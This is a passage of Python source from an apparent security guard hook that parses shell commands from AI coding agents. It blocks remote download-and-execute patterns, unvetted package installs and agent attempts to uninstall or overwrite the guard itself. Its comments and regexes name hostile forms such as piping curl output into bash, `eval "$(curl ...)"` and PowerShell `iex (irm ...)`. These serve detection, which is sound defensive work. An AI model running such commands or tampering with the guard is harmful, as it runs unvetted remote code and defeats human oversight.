                if fl == "--":
                    j += 1
                    break
                if "v" in fl[1:] or "V" in fl[1:]:
                    is_lookup = True
                    break
                j += 1
            if is_lookup:
                break
            i = j
            continue
        if base in ("env", "nohup", "sudo", "nice", "exec", "stdbuf"):
            val_flags = _WRAPPER_VAL_FLAGS.get(base, frozenset())
            i += 1
            while i < n and seg[i].startswith("-"):
                fl = seg[i]
                if fl == "--":
                    i += 1
                    break
                if fl in val_flags:
                    i += 2
                    continue
                # Bundled short flag ending in a value flag (e.g. `sudo -Eu root`)
                if not fl.startswith("--") and len(fl) > 2 and f"-{fl[-1]}" in val_flags and "=" not in fl:
                    i += 2
                    continue
                i += 1
            continue
        if base in ("timeout", "gtimeout"):
            val_flags = _WRAPPER_VAL_FLAGS[base]
            i += 1
            while i < n and seg[i].startswith("-"):
                fl = seg[i]
                if fl == "--":
                    i += 1
                    break
                if fl in val_flags:
                    i += 2
                    continue
                i += 1
            if i < n:
                i += 1  # duration operand
            continue
        break
    return seg[i:]


def _extract_runner_positionals(tokens: list[str], value_flags: frozenset[str]) -> list[str]:
    pos: list[str] = []
    skip_next = False
    after_dd = False
    for tok in tokens:
        if skip_next:
            skip_next = False
            continue
        if after_dd:
            pos.append(tok)
            continue
        if tok == "--":
            after_dd = True
            continue
        if tok in value_flags:
            skip_next = True
            continue
        if tok.startswith("-"):
            continue
        pos.append(tok)
    return pos


def _extract_runner_call_cmds(tokens: list[str], value_flags: frozenset[str]) -> list[str]:
    """Extract `-c <cmd>` / `--call <cmd>` / `--call=<cmd>` values from npx/npm-exec/bunx/pnpx."""
    calls: list[str] = []
    i = 0
    n = len(tokens)
    while i < n:
        tok = tokens[i]
        if tok == "--":
            break
        if tok in ("-c", "--call") and i + 1 < n:
            calls.append(tokens[i + 1])
            i += 2
            continue
        if tok.startswith("--call="):
            calls.append(tok.split("=", 1)[1])
            i += 1
            continue
        if tok in value_flags:
            i += 2
            continue
        i += 1
    return calls


def _norm_exec_target(path_str: str, cur_dir: str) -> str:
    s = path_str.strip().strip("\"'").replace("\\", "/")
    if not s or s == "-":
        return ""
    if s.startswith("//"):
        s = "/" + s.lstrip("/")
    is_abs = s.startswith(("/", "~", "$", "%")) or bool(re.match(r"^[A-Za-z]:/", s))
    if not is_abs and cur_dir:
        s = f"{cur_dir.rstrip('/')}/{s}"
    if s.startswith("//"):
        s = "/" + s.lstrip("/")
    if s.startswith("~/"):
        tail = posixpath.normpath(s[2:])
        return "~" if tail == "." else f"~/{tail}"
    if s.startswith(("$", "%")) or re.match(r"^[A-Za-z]:/", s):
        parts = s.split("/", 1)
        if len(parts) == 2 and parts[1]:
            tail = posixpath.normpath(parts[1])
            return parts[0] if tail == "." else f"{parts[0]}/{tail}"
        return s
    return posixpath.normpath(s)


def _url_basename(rest: list[str]) -> str | None:
    joined = " ".join(rest)
    for raw_url in URL_RE.findall(joined):
        if _is_loopback_url(raw_url):
            continue
        path_part = urlparse(raw_url).path.rstrip("/")
        leaf = posixpath.basename(path_part)
        if leaf and leaf not in (".", ".."):
            return leaf
    for tok in rest:
        if tok.startswith("-"):
            continue
        if "." in tok and "/" in tok and not tok.startswith((".", "/", "~")):
            leaf = posixpath.basename(tok.split("?", 1)[0].rstrip("/"))
            if leaf and leaf not in (".", ".."):
                return leaf
    return None


def _extract_fetch_targets(exe: str, rest: list[str], redirs: list[str], cur_dir: str) -> set[str]:
    targets: set[str] = set()
    for r in redirs:
        norm = _norm_exec_target(r, cur_dir)
        if norm:
            targets.add(norm)

    value_flags = {"-o", "--output", "-outfile", "--outfile"}
    dir_flags = {"-p", "--directory-prefix", "--output-dir"}
    if exe == "wget":
        value_flags.add("-O")
        value_flags.add("--output-document")

    explicit_outs: list[str] = []
    prefix_dir = ""
    i = 0
    while i < len(rest):
        tok = rest[i]
        low = tok.lower()
        is_combined_val = (
            tok.startswith("-")
            and not tok.startswith("--")
            and len(tok) > 2
            and (
                (exe == "curl" and tok.endswith("o") and all(c in _CURL_BOOL_SHORT_FLAGS for c in tok[1:-1]))
                or (exe == "wget" and tok.endswith("O") and all(c in _WGET_BOOL_SHORT_FLAGS for c in tok[1:-1]))
            )
        )
        is_combined_dir = (
            exe == "wget"
            and tok.startswith("-")
            and not tok.startswith("--")
            and len(tok) > 2
            and tok.endswith("P")
            and all(c in _WGET_BOOL_SHORT_FLAGS for c in tok[1:-1])
        )
        if (low in value_flags or is_combined_val) and i + 1 < len(rest):
            target = rest[i + 1]
            if target != "-":
                explicit_outs.append(target)
            i += 2
            continue
        if (low in dir_flags or is_combined_dir) and i + 1 < len(rest):
            prefix_dir = rest[i + 1]
            i += 2
            continue
        if "=" in tok and tok.startswith("-"):
            flag_name, val = tok.split("=", 1)
            fn_low = flag_name.lower()
            if fn_low in value_flags or fn_low in ("--output", "--output-document"):
                if val != "-":
                    explicit_outs.append(val)
            elif fn_low in dir_flags:
                prefix_dir = val
        else:
            out_f, out_d = _extract_attached_short_out(exe, tok)
            if out_f and out_f != "-":
                explicit_outs.append(out_f)
            if out_d:
                prefix_dir = out_d
        i += 1

    # Resolve explicit outputs (curl `--output-dir` applies to relative `-o` targets too)
    base_dir = _norm_exec_target(prefix_dir, cur_dir) if (exe == "curl" and prefix_dir) else cur_dir
    for target in explicit_outs:
        norm = _norm_exec_target(target, base_dir)
        if norm:
            targets.add(norm)

    leaf = _url_basename(rest)
    if prefix_dir and leaf:
        writes_remote_name = (exe == "wget") or (
            exe == "curl"
            and any(
                t == "--remote-name" or (t.startswith("-") and not t.startswith("--") and "O" in t[1:])
                for t in rest
            )
        )
        if writes_remote_name or not explicit_outs:
            norm = _norm_exec_target(f"{prefix_dir.rstrip('/')}/{leaf}", cur_dir)
            if norm:
                targets.add(norm)
    elif not explicit_outs and leaf:
        writes_cwd = False
        if exe == "wget":
            writes_cwd = not any(
                t in ("-O-", "-qO-") or (t == "-O" and idx + 1 < len(rest) and rest[idx + 1] == "-")
                for idx, t in enumerate(rest)
            )
        elif exe == "curl":
            writes_cwd = any(
                t == "--remote-name" or (t.startswith("-") and not t.startswith("--") and "O" in t[1:])
                for t in rest
            )
        if writes_cwd:
            norm = _norm_exec_target(leaf, cur_dir)
            if norm:
                targets.add(norm)
    return targets


def _extract_exec_target(
    core: list[str],
    cur_dir: str,
    in_redirs: list[str] | None = None,
) -> str | None:
    if not core:
        return None
    cmd0 = core[0]
    exe = _exe_name(cmd0)
    rest = core[1:]

    if cmd0 == "&" and rest:
        return _norm_exec_target(rest[0], cur_dir) or None
    if exe in SCRIPT_EXECUTORS and exe not in ("eval", "exec"):
        parsed = _parse_interpreter_invocation(exe, rest)
        if parsed.mode == "file" and parsed.script_file:
            return _norm_exec_target(parsed.script_file, cur_dir) or None
        if parsed.mode == "stdin" and in_redirs:
            for r in in_redirs:
                if not r.startswith("<("):
                    return _norm_exec_target(r, cur_dir) or None
        return None
    if "/" in cmd0 or "\\" in cmd0 or _is_temp_path(cmd0):
        return _norm_exec_target(cmd0, cur_dir) or None
    return None


def _is_inline_remote_fetch_exec_code(exe: str, code: str) -> bool:
    if not code:
        return False
    urls = URL_RE.findall(code)
    if urls and all(_is_loopback_url(u) for u in urls):
        return False
    if exe in ("python", "python3"):
        return bool(PY_INLINE_NET_RE.search(code) and PY_INLINE_EXEC_RE.search(code))
    if exe in ("node", "bun", "deno"):
        return bool(JS_INLINE_NET_RE.search(code) and JS_INLINE_EXEC_RE.search(code))
    if exe in ("ruby", "perl", "php"):
        return bool(OTHER_INLINE_NET_RE.search(code) and OTHER_INLINE_EXEC_RE.search(code))
    return False


def _is_inline_remote_fetch_exec(exe: str, rest: list[str]) -> bool:
    code = _extract_inline_runtime_code(exe, rest)
    if not code:
        return False
    if _is_inline_remote_fetch_exec_code(exe, code):
        return True
    # Also catch `ruby -ropen-uri -e"eval(...)"` and `perl -MLWP::Simple -E"eval(...)"` where net lib is in CLI flags
    if exe in ("ruby", "perl") and OTHER_INLINE_EXEC_RE.search(code):
        joined_flags = " ".join(rest)
        urls = URL_RE.findall(code)
        if urls and all(_is_loopback_url(u) for u in urls):
            return False
        if OTHER_INLINE_NET_RE.search(joined_flags):
            return True
    return False


def _has_sed_or_perl_inplace(exe: str, rest: list[str]) -> bool:
    """Detect `-i` / `--in-place` including combined short flags (`perl -pi -e`, `sed -Ei ''`)."""
    i = 0
    n = len(rest)
    while i < n:
        tok = rest[i]
        if tok == "--":
            break
        if tok == "--in-place" or tok.startswith("--in-place="):
            return True
        if tok in ("-e", "-f") or (exe == "perl" and tok == "-E"):
            i += 2
            continue
        if tok.startswith("-") and not tok.startswith("--") and len(tok) > 1:
            # Stop scanning chars in bundle if `-e`/`-f`/`-E` starts an attached expression
            for ch in tok[1:]:
                if ch == "i":
                    return True
                if ch in ("e", "f") or (exe == "perl" and ch == "E"):
                    break
        i += 1
    return False


def _extract_mv_cp_operands(rest: list[str]) -> tuple[list[str], str | None]:
    """Parse `mv`/`cp`/`ln` args into (positional_operands, target_dir_from_dash_t)."""
    operands: list[str] = []
    target_dir: str | None = None
    i = 0
    n = len(rest)
    after_dd = False
    while i < n:
        tok = rest[i]
        if after_dd:
            operands.append(tok)
            i += 1
            continue
        if tok == "--":
            after_dd = True
            i += 1
            continue
        if tok in ("-t", "--target-directory") and i + 1 < n:
            target_dir = rest[i + 1]
            i += 2
            continue
        if tok.startswith("--target-directory="):
            target_dir = tok.split("=", 1)[1]
            i += 1
            continue
        if tok in ("-S", "--suffix", "-Z", "--context"):
            i += 2
            continue
        if tok.startswith("-"):
            i += 1
            continue
        operands.append(tok)
        i += 1
    return operands, target_dir


def _is_guard_protected_path(path_str: str, cur_dir: str = "", *, include_parent: bool = False) -> bool:
    norm = _norm_exec_target(path_str, cur_dir)
    if not norm:
        return False
    if GUARD_PROTECTED_PATH_RE.search(norm):
        return True
    if include_parent and GUARD_PROTECTED_PARENT_RE.search(norm):
        return True
    return False


def _is_guard_self_tamper(
    core: list[str],
    redirs: list[str],
    cur_dir: str = "",
    heredocs: list[str] | None = None,
) -> bool:
    if any(_is_guard_protected_path(r, cur_dir, include_parent=True) for r in redirs):
        return True
    if not core:
        return False
    exe = _exe_name(core[0])
    rest = core[1:]

    # Block agent-driven `skillvet hook uninstall` or `python3[.x] [flags] -m skillvet hook uninstall`
    if exe == "skillvet":
        pos = [t.lower() for t in rest if not t.startswith("-")]
        if len(pos) >= 2 and pos[0] == "hook" and pos[1] == "uninstall":
            return True
    elif exe in ("python", "python3"):
        parsed = _parse_interpreter_invocation(exe, rest)
        if parsed.mode == "module" and parsed.module_name == "skillvet":
            pos = [t.lower() for t in parsed.remaining_args if not t.startswith("-")]
            if len(pos) >= 2 and pos[0] == "hook" and pos[1] == "uninstall":
                return True

    # Direct destructive / write commands targeting protected hook configs or `.gemini/config/plugins` parent
    if exe in ("rm", "rmdir", "unlink", "truncate", "tee", "chmod", "chown"):
        if any(_is_guard_protected_path(t, cur_dir, include_parent=True) for t in rest if not t.startswith("-")):
            return True
    elif exe == "mv":
        operands, target_dir = _extract_mv_cp_operands(rest)
        if target_dir:
            if _is_guard_protected_path(target_dir, cur_dir, include_parent=True):
                return True
            if any(
                _is_guard_protected_path(f"{target_dir.rstrip('/')}/{posixpath.basename(s.rstrip('/'))}", cur_dir, include_parent=True)
                for s in operands
            ):
                return True
        if any(_is_guard_protected_path(t, cur_dir, include_parent=True) for t in operands):
            return True
        if len(operands) >= 2:
            dst = operands[-1]
            if any(
                _is_guard_protected_path(f"{dst.rstrip('/')}/{posixpath.basename(s.rstrip('/'))}", cur_dir, include_parent=True)
                for s in operands[:-1]
            ):
                return True
    elif exe in ("cp", "install"):
        operands, target_dir = _extract_mv_cp_operands(rest)
        if target_dir:
            if _is_guard_protected_path(target_dir, cur_dir):
                return True
            if any(
                _is_guard_protected_path(f"{target_dir.rstrip('/')}/{posixpath.basename(s.rstrip('/'))}", cur_dir)
                for s in operands
            ):
                return True
        if len(operands) >= 2:
            dst = operands[-1]
            if _is_guard_protected_path(dst, cur_dir):
                return True
            if any(
                _is_guard_protected_path(f"{dst.rstrip('/')}/{posixpath.basename(s.rstrip('/'))}", cur_dir)
                for s in operands[:-1]
            ):
                return True
    elif exe == "ln":
        operands, target_dir = _extract_mv_cp_operands(rest)
        if target_dir:
            if _is_guard_protected_path(target_dir, cur_dir, include_parent=True):
                return True
            if any(
                _is_guard_protected_path(f"{target_dir.rstrip('/')}/{posixpath.basename(s.rstrip('/'))}", cur_dir, include_parent=True)
                for s in operands
            ):
                return True
        if len(operands) >= 2:
            dst = operands[-1]
            if _is_guard_protected_path(dst, cur_dir, include_parent=True):
                return True
            if any(
                _is_guard_protected_path(f"{dst.rstrip('/')}/{posixpath.basename(s.rstrip('/'))}", cur_dir, include_parent=True)
                for s in operands[:-1]
            ):
                return True
        if len(operands) == 1 and cur_dir and _is_guard_protected_path(
            posixpath.basename(operands[0].rstrip("/")), cur_dir, include_parent=True
        ):
            return True
    elif exe == "dd":
        for t in rest:
            if t.startswith("of="):
                if _is_guard_protected_path(t[3:], cur_dir, include_parent=True):
                    return True
    elif exe == "rsync":
        has_delete = any(t == "--delete" or t.startswith("--delete-") for t in rest)
        rsync_val_flags = frozenset({
            "-e", "--rsh", "--exclude", "--include", "--filter", "-f", "--exclude-from",
            "--include-from", "--files-from", "--compare-dest", "--copy-dest", "--link-dest",
            "--backup-dir", "--suffix", "--log-file", "--bwlimit", "--chmod", "--chown",
        })
        operands = _extract_runner_positionals(rest, rsync_val_flags)
        if len(operands) >= 2:
            dst = operands[-1]
            if _is_guard_protected_path(dst, cur_dir, include_parent=has_delete):
                return True
    elif exe == "patch":
        patch_val_flags = frozenset({"-p", "--strip", "-i", "--input", "-d", "--directory", "-b", "-B", "-z", "-F"})
        patch_dir = cur_dir
        i = 0
        operands = []
        while i < len(rest):
            tok = rest[i]
            if tok in ("-d", "--directory") and i + 1 < len(rest):
                patch_dir = _norm_exec_target(rest[i + 1], cur_dir)
                i += 2
                continue
            if tok in ("-o", "--output") and i + 1 < len(rest):
                if _is_guard_protected_path(rest[i + 1], patch_dir):
                    return True
                i += 2
                continue
            if tok in patch_val_flags:
                i += 2
                continue
            if tok.startswith("-"):
                i += 1
                continue
            operands.append(tok)
            i += 1
        if patch_dir and _is_guard_protected_path(patch_dir):
            return True
        if any(_is_guard_protected_path(op, patch_dir) for op in operands):
            return True
    elif exe in ("sed", "perl"):
        if _has_sed_or_perl_inplace(exe, rest):
            if any(_is_guard_protected_path(t, cur_dir) for t in rest if not t.startswith("-")):
                return True

    if exe in RUNTIME_PIPE_SINKS:
        parsed = _parse_interpreter_invocation(exe, rest)
        code_blobs: list[str] = []
        if parsed.mode == "inline" and parsed.inline_code:
            code_blobs.append(parsed.inline_code)
        if parsed.mode == "stdin" and heredocs:
            code_blobs.extend(heredocs)
        for code in code_blobs:
            if not GUARD_INLINE_MUTATE_RE.search(code):
                continue
            if GUARD_PROTECTED_PATH_RE.search(code) or GUARD_PROTECTED_PARENT_INLINE_RE.search(code):
                return True
            # Relative path write while CWD is already inside a protected directory
            if cur_dir:
                norm_cwd = _norm_exec_target(cur_dir, "")
                if GUARD_PROTECTED_PATH_RE.search(norm_cwd):
                    return True
                if re.search(r"(?i)(?:^|[/~])\.claude$", norm_cwd) and "settings.json" in code.lower():
                    return True

    return False


def _procsub_inner(tok: str, kind: str) -> str | None:
    """If `tok` is `<(...)` (kind='<') or `>(...)` (kind='>'), return inner command text."""
    prefix = f"{kind}("
    if tok.startswith(prefix) and tok.endswith(")") and len(tok) > 3:
        return tok[2:-1]
    return None


def _procsub_contains_remote_fetch(inner: str) -> bool:
    for op in _parse_command_ops(inner):
        core = _strip_leading_wrappers(op.argv)
        if core and _is_remote_fetch(_exe_name(core[0]), core[1:]):
            return True
    return False


def _procsub_is_pipe_sink(inner: str) -> bool:
    for op in _parse_command_ops(inner):
        core = _strip_leading_wrappers(op.argv)
        if core and _is_pipe_exec_sink(_exe_name(core[0]), core[1:]):
            return True
    return False


def _parse_xargs_command(rest: list[str]) -> tuple[list[str], str | None]:
    """Return (target_command_argv, replace_str) from `xargs` arguments."""
    replace_str: str | None = None
    i = 0
    n = len(rest)
    while i < n:
        tok = rest[i]
        if tok == "--":
            return rest[i + 1 :], replace_str
        if tok in ("-I", "--replace"):
            if i + 1 < n:
                replace_str = rest[i + 1]
                i += 2
                continue
            i += 1
            continue
        if tok.startswith("-I") and len(tok) > 2:
            replace_str = tok[2:]
            i += 1
            continue
        if tok.startswith("--replace="):
            replace_str = tok.split("=", 1)[1] or "{}"
            i += 1
            continue
        if tok in _XARGS_VAL_FLAGS:
            i += 2
            continue
        if tok.startswith("-"):
            i += 1
            continue
        return rest[i:], replace_str
    return [], replace_str


def _is_xargs_pipe_exec_sink(rest: list[str]) -> bool:
    xargs_cmd, replace_str = _parse_xargs_command(rest)
    if not xargs_cmd:
        return False
    x_core = _strip_leading_wrappers(xargs_cmd)
    if not x_core:
        return False
    x_exe = _exe_name(x_core[0])
    x_rest = x_core[1:]
    if x_exe in ("eval", "exec"):
        return True
    if x_exe not in SHELL_PIPE_SINKS and x_exe not in RUNTIME_PIPE_SINKS:
        return False
    parsed = _parse_interpreter_invocation(x_exe, x_rest)
    if parsed.mode == "stdin":
        return True
    if parsed.mode == "inline":
        # e.g. `curl ... | xargs -0 sh -c` (inline arg omitted because xargs appends stdin as the arg!)
        if parsed.inline_code is None:
            return True
        if replace_str and replace_str in parsed.inline_code:
            return True
        if re.search(r"\{\}|\$[01@*]|\$\{[01@*]\}", parsed.inline_code):
            return True
        return _is_pipe_exec_sink(x_exe, x_rest)
    return False


def check_segment(
    seg: list[str],
    depth: int = 0,
    *,
    block_temp_exec: bool = False,
    cur_dir: str = "",
) -> tuple[str, str] | None:
    """Inspect a single shell command segment.

    Returns (rule_code, human_reason) if blocked, otherwise None.
    """
    if depth > MAX_UNWRAP_DEPTH:
        return None
    core = _strip_leading_wrappers(seg)
    if not core:
        return None

    exe = _exe_name(core[0])
    rest = core[1:]

    # Block agent attempts to uninstall or overwrite skillvet / Claude PreToolUse guard configs
    if _is_guard_self_tamper(core, [], cur_dir=cur_dir):
        return (
            "GUARD_SELF_TAMPER",
            "skillvet guard blocked modifying or uninstalling PreToolUse hook configuration "
            "from an agent command. Perform hook changes manually in your own terminal, or "
            "set SKILLVET_HOOK_DISABLE=1 only after explicit human approval.",
        )

    # Block inline scripting network download-and-execute (`python3 -c "exec(urlopen(...))"`, `node -e "fetch(...).then(eval)"`)
    if exe in RUNTIME_PIPE_SINKS and _is_inline_remote_fetch_exec(exe, rest):
        return (
            "INLINE_REMOTE_FETCH_EXEC",
            "skillvet guard blocked inline scripting remote fetch-and-execute "
            "(`python -c` / `node -e` downloading and executing remote code). Inspect the remote "
            "payload read-only first, or set SKILLVET_HOOK_DISABLE=1 after explicit human approval.",
        )

    # Block `bash -c "$(curl ...)"`, `eval "$(wget -qO- ...)"`, `python3 -c "$(curl ...)"`
    if exe in SCRIPT_EXECUTORS and rest and _is_remote_fetch_subst(" ".join(rest)):
        return (
            "REMOTE_FETCH_PIPE_EXEC",
            "skillvet guard blocked executing remotely fetched code via command substitution "
            "(`bash -c \"$(curl ...)\"` / `eval \"$(curl ...)\"`). Download and inspect the script "
            "read-only first, or set SKILLVET_HOOK_DISABLE=1 only after explicit human approval.",
        )

    # Recursively inspect `eval '...'`
    if exe == "eval" and rest:
        eval_args = rest[1:] if rest[0] == "--" else rest
        if eval_args:
            hit = _inspect_command_depth(
                " ".join(eval_args), depth + 1, block_temp_exec=block_temp_exec, cwd=cur_dir
            )
            if hit:
                return hit

    # Unwrap `sh -c "..."`, `bash -o errexit -c "..."`, `bash +e -c "..."`, `pwsh -Command "..."`
    if exe in SUBSHELL_BINS and rest:
        parsed_sub = _parse_interpreter_invocation(exe, rest)
        if parsed_sub.mode == "inline" and parsed_sub.inline_code:
            hit = _inspect_command_depth(
                parsed_sub.inline_code, depth + 1, block_temp_exec=block_temp_exec, cwd=cur_dir
            )
            if hit:
                return hit

    # Recursively inspect `find ... -exec <cmd> \;` / `-execdir` / `-ok` / `-okdir`
    if exe == "find" and rest:
        i = 0
        while i < len(rest):
            if rest[i] in ("-exec", "-execdir", "-ok", "-okdir"):
                j = i + 1
                sub_cmd: list[str] = []
                while j < len(rest) and rest[j] not in (";", "+"):
                    sub_cmd.append(rest[j])
                    j += 1
                if sub_cmd:
                    hit = check_segment(sub_cmd, depth=depth + 1, block_temp_exec=block_temp_exec, cur_dir=cur_dir)
                    if hit:
                        return hit
                i = j + 1
            else:
                i += 1

    # Recursively inspect `xargs ... <cmd>`
    if exe == "xargs" and rest:
        xargs_cmd, _ = _parse_xargs_command(rest)
        if xargs_cmd:
            hit = check_segment(xargs_cmd, depth=depth + 1, block_temp_exec=block_temp_exec, cur_dir=cur_dir)
            if hit:
                return hit

    # Block process substitution remote exec: `bash <(curl ...)`, `bash <(/usr/bin/curl ...)`, `source <(wget ...)`
    for tok in rest:
        inner_in = _procsub_inner(tok, "<")
        if inner_in is not None:
            if exe in SCRIPT_EXECUTORS and _procsub_contains_remote_fetch(inner_in):
                return (
                    "REMOTE_FETCH_PIPE_EXEC",
                    "skillvet guard blocked remote script execution via process substitution "
                    "(`< (curl/wget ...)`). Download and inspect the script read-only first, "
                    "or set SKILLVET_HOOK_DISABLE=1 only after explicit human approval.",
                )
            hit = _inspect_command_depth(inner_in, depth + 1, block_temp_exec=block_temp_exec, cwd=cur_dir)
            if hit:
                return hit
        inner_out = _procsub_inner(tok, ">")
        if inner_out is not None:
            hit = _inspect_command_depth(inner_out, depth + 1, block_temp_exec=block_temp_exec, cwd=cur_dir)
            if hit:
                return hit

    # Block PowerShell inline download-and-execute: `iex (irm https://...)`
    if exe in ("iex", "invoke-expression") and rest:
        joined_rest = " ".join(rest)
        if re.search(r"\b(?:irm|iwr|invoke-restmethod|invoke-webrequest|downloadstring|curl|wget)\b", joined_rest, re.IGNORECASE):
            urls = URL_RE.findall(joined_rest)
            if not urls or any(not _is_loopback_url(u) for u in urls):
                return (
                    "REMOTE_FETCH_PIPE_EXEC",
                    "skillvet guard blocked PowerShell remote download-and-execute (`iex`/`Invoke-Expression`). "
                    "Inspect the script read-only first, or set SKILLVET_HOOK_DISABLE=1 only after explicit human approval.",
                )

    # Block direct fetch from ephemeral *.surge.sh staging hosts (with O(N) literal short-circuit)
    if exe in FETCH_BINS:
        if any(_contains_surge_sh(tok) for tok in rest):
            return (
                "SURGE_SH_DIRECT_FETCH",
                "skillvet guard blocked direct fetch from ephemeral `*.surge.sh` host "
                "(known LeaderboardCoup supply-chain stager). Inspect the source read-only "
                "first or set SKILLVET_HOOK_DISABLE=1 only after explicit human approval.",
            )

    # Detect `skills add` / `npx skills add` / `bunx skills add` / `pnpm dlx skills add` / `npx -p skills -c '...'`
    pkg_args: list[str] | None = None
    runner_val_flags = frozenset({"-p", "--package", "-c", "--call", "--registry", "--userconfig", "--cache"})
    if exe == "skills":
        pkg_args = rest
    elif exe in DLX_RUNNERS:
        for call_cmd in _extract_runner_call_cmds(rest, runner_val_flags):
            hit = _inspect_command_depth(call_cmd, depth + 1, block_temp_exec=block_temp_exec, cwd=cur_dir)
            if hit:
                return hit
        pos = _extract_runner_positionals(rest, runner_val_flags)
        if pos and SKILLS_PKG_RE.match(pos[0]):
            pkg_args = pos[1:]
    elif exe in ("pnpm", "yarn", "npm", "bun") and rest:
        # Skip leading global flags (e.g. `npm --quiet exec`, `pnpm --silent dlx`, `pnpm -C /tmp dlx`)
        sub_idx = 0
        while sub_idx < len(rest):
            t = rest[sub_idx]
            if t == "--":
                sub_idx += 1
                break
            if t in _PKG_MGR_GLOBAL_VAL_FLAGS:
                sub_idx += 2
                continue
            if t.startswith("-"):
                sub_idx += 1
                continue
            break
        if sub_idx < len(rest):
            sub = rest[sub_idx].lower()
            sub_rest = rest[sub_idx + 1 :]
            if (
                (exe in ("pnpm", "yarn") and sub == "dlx")
                or (exe == "npm" and sub == "exec")
                or (exe == "bun" and sub == "x")
            ):
                for call_cmd in _extract_runner_call_cmds(sub_rest, runner_val_flags):
                    hit = _inspect_command_depth(call_cmd, depth + 1, block_temp_exec=block_temp_exec, cwd=cur_dir)
                    if hit:
                        return hit
                pos = _extract_runner_positionals(sub_rest, runner_val_flags)
                if pos and SKILLS_PKG_RE.match(pos[0]):
                    pkg_args = pos[1:]

    if pkg_args is not None:
        for tok in pkg_args:
            if tok == "--" or tok.startswith("-"):
                continue
            if tok.lower() in ("add", "i", "install"):
                return (
                    "UNVETTED_SKILLS_ADD",
                    "skillvet guard blocked unattended `skills add` installation from an "
                    "untrusted registry (skills.sh / LeaderboardCoup protection). Use "
                    "`skillvet safe-add <owner/repo>` to clone in isolation and run a "
                    "read-only static security scan before installing.",
                )
            break

    return None


def _update_cd_state(
    rest: list[str],
    cur_dir: str,
    prev_dir: str,
    mktemp_vars: dict[str, int],
) -> tuple[str, str, bool]:
    """Parse `cd`/`pushd` flags (`-L`, `-P`, `--`, `-`) and resolve against `cur_dir`."""
    target_dir: str | None = None
    i = 0
    while i < len(rest):
        tok = rest[i]
        if tok == "--":
            if i + 1 < len(rest):
                target_dir = rest[i + 1]
            break
        if tok == "-":
            target_dir = "-"
            break
        if tok.startswith("-") and len(tok) > 1 and all(c in "LPe@" for c in tok[1:]):
            i += 1
            continue
        if tok.startswith("-"):
            i += 1
            continue
        target_dir = tok
        break

    if target_dir is None:
        new_dir = "~"
    elif target_dir == "-":
        new_dir = prev_dir or cur_dir
    else:
        new_dir = _norm_exec_target(target_dir, cur_dir)

    in_temp = _is_temp_dir(new_dir) or _is_mktemp_var_ref(new_dir, mktemp_vars)
    return new_dir, cur_dir, in_temp


def _propagate_mv_cp_taint(
    rest: list[str],
    cur_dir: str,
    in_temp_dir: bool,
    fetched_to_temp: bool,
    fetched_targets: set[str],
    mktemp_vars: dict[str, int],
) -> bool:
    """Propagate downloaded file taint through `mv` and `cp`. Returns updated `fetched_to_temp`."""
    operands, target_dir = _extract_mv_cp_operands(rest)

    def _is_src_tainted(src: str, norm_src: str) -> bool:
        if norm_src in fetched_targets:
            return True
        if fetched_to_temp:
            if _is_temp_path(src) or _is_mktemp_var_ref(src, mktemp_vars):
                return True
            if in_temp_dir and not re.match(r"^(?:[/~$%]|[A-Za-z]:[\\/])", src):
                return True
        return False

    if target_dir is not None:
        for src in operands:
            norm_src = _norm_exec_target(src, cur_dir)
            if norm_src and _is_src_tainted(src, norm_src):
                leaf = posixpath.basename(norm_src)
                if leaf and leaf not in (".", ".."):
                    dst_norm = _norm_exec_target(f"{target_dir.rstrip('/')}/{leaf}", cur_dir)
                    if dst_norm:
                        fetched_targets.add(dst_norm)
                if _is_temp_dir(target_dir) or _is_temp_path(target_dir) or _is_mktemp_var_ref(target_dir, mktemp_vars):
                    fetched_to_temp = True
        return fetched_to_temp

    if len(operands) < 2:
        return fetched_to_temp

    srcs = operands[:-1]
    dst = operands[-1]
    norm_dst = _norm_exec_target(dst, cur_dir)
    if not norm_dst:
        return fetched_to_temp

    for src in srcs:
        norm_src = _norm_exec_target(src, cur_dir)
        if not norm_src or not _is_src_tainted(src, norm_src):
            continue
        leaf = posixpath.basename(norm_src)
        if dst.endswith("/") or len(srcs) > 1 or dst in (".", ".."):
            if leaf and leaf not in (".", ".."):
                tainted = _norm_exec_target(f"{norm_dst.rstrip('/')}/{leaf}", cur_dir)
                if tainted:
                    fetched_targets.add(tainted)
        else:
            fetched_targets.add(norm_dst)
            if leaf and leaf not in (".", ".."):
                # Also handle `mv /tmp/a.sh ./existing_dir` (dir without trailing slash)
                tainted_in_dir = _norm_exec_target(f"{norm_dst.rstrip('/')}/{leaf}", cur_dir)
                if tainted_in_dir:
                    fetched_targets.add(tainted_in_dir)
        if _is_temp_dir(dst) or _is_temp_path(dst) or _is_mktemp_var_ref(dst, mktemp_vars):
            fetched_to_temp = True
    return fetched_to_temp


def _inspect_command_depth(
    cmd: str,
    depth: int,
    *,
    block_temp_exec: bool = False,
    cwd: str | None = None,
) -> tuple[str, str] | None:
    if depth > MAX_UNWRAP_DEPTH or not cmd or not cmd.strip():
        return None

    ops = _parse_command_ops(cmd)
    cur_dir = _norm_exec_target(cwd, "") if cwd else ""
    prev_dir = cur_dir
    in_temp_dir = _is_temp_dir(cur_dir) if cur_dir else False
    fetched_to_temp = False
    fetched_targets: set[str] = set()
    mktemp_vars: dict[str, int] = {}
    pipe_has_remote_fetch = False
    pipe_heredocs: list[str] = []

    subshell_dir_stack: list[tuple[str, str, bool]] = []
    group_fetch_stack: list[bool] = []

    for op in ops:
        argv = op.argv
        out_redirs = op.out_redirs
        in_redirs = op.in_redirs
        heredocs = op.heredocs
        subst_cmds = op.subst_cmds
        next_op = op.next_op

        for _ in range(op.subshell_opens):
            subshell_dir_stack.append((cur_dir, prev_dir, in_temp_dir))
        for _ in range(op.group_opens):
            group_fetch_stack.append(False)

        _update_mktemp_vars(argv, mktemp_vars)
        core = _strip_leading_wrappers(argv)

        if _is_guard_self_tamper(core, out_redirs, cur_dir=cur_dir, heredocs=heredocs):
            return (
                "GUARD_SELF_TAMPER",
                "skillvet guard blocked modifying or uninstalling PreToolUse hook configuration "
                "from an agent command. Perform hook changes manually in your own terminal, or "
                "set SKILLVET_HOOK_DISABLE=1 only after explicit human approval.",
            )

        # Check process substitution in `in_redirs` (e.g. `< <(curl ...) bash` or `bash < <(curl ...)`) and `out_redirs` (`> >(sh)`)
        if core:
            exe_pre = _exe_name(core[0])
            for r in in_redirs:
                inner_in = _procsub_inner(r, "<")
                if inner_in is not None:
                    if exe_pre in SCRIPT_EXECUTORS and _procsub_contains_remote_fetch(inner_in):
                        return (
                            "REMOTE_FETCH_PIPE_EXEC",
